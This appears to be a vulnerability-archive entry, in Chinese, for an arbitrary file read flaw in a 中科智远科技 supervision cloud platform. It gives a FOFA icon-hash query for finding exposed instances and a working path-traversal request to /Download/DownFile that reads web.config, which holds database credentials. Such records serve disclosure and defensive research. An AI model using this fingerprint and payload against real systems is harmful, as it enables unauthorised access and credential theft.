---
title: 中科智远科技-综合监管云平台DownFile存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 综合监管云平台
published: '2024-07-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7452.html
biupoc_url: https://poc.biu.life/ti/0KlYyONUXaV7k3LsV5TpwJABTxmaybI7gat5xxyKUL0ZCTPI-p2Z9Rp0sHgeB14k-QfVKoK03s7zc-F0yp_3hxutab60fcMJSBkq1JjkYPTulhcQO2VN0VJ45_ZoV3k8yRkJZRrIkJTn
references:
- https://www.ddpoc.com/DVB-2024-7452.html
---

# 中科智远科技-综合监管云平台DownFile存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0KlYyONUXaV7k3LsV5TpwJABTxmaybI7gat5xxyKUL0ZCTPI-p2Z9Rp0sHgeB14k-QfVKoK03s7zc-F0yp_3hxutab60fcMJSBkq1JjkYPTulhcQO2VN0VJ45_ZoV3k8yRkJZRrIkJTn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：综合监管云平台
- **收录日期**：2024-07-10
- **PoC 状态**：Public

## 描述

中科智远科技-综合监管云平台 /Download/DownFile 存在任意文件读取漏洞，读取数据库配置文件导致数据泄露。

## PoC

```http
## 中科智远科技-综合监管云平台DownFile存在任意文件读取漏洞



中科智远科技-综合监管云平台 /Download/DownFile 存在任意文件读取漏洞，读取数据库配置文件导致数据泄露。





## fofa



```

icon_hash="-227059202"

```



## poc



```

/Download/DownFile?fileName=../web.config

```



![image-20240707202558023](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407072025096.png)
```

独立文件：[`pocs/2024/2024_中科智远科技-综合监管云平台downfile存在任意文件读取漏洞.http`](../../pocs/2024/2024_中科智远科技-综合监管云平台downfile存在任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7452.html
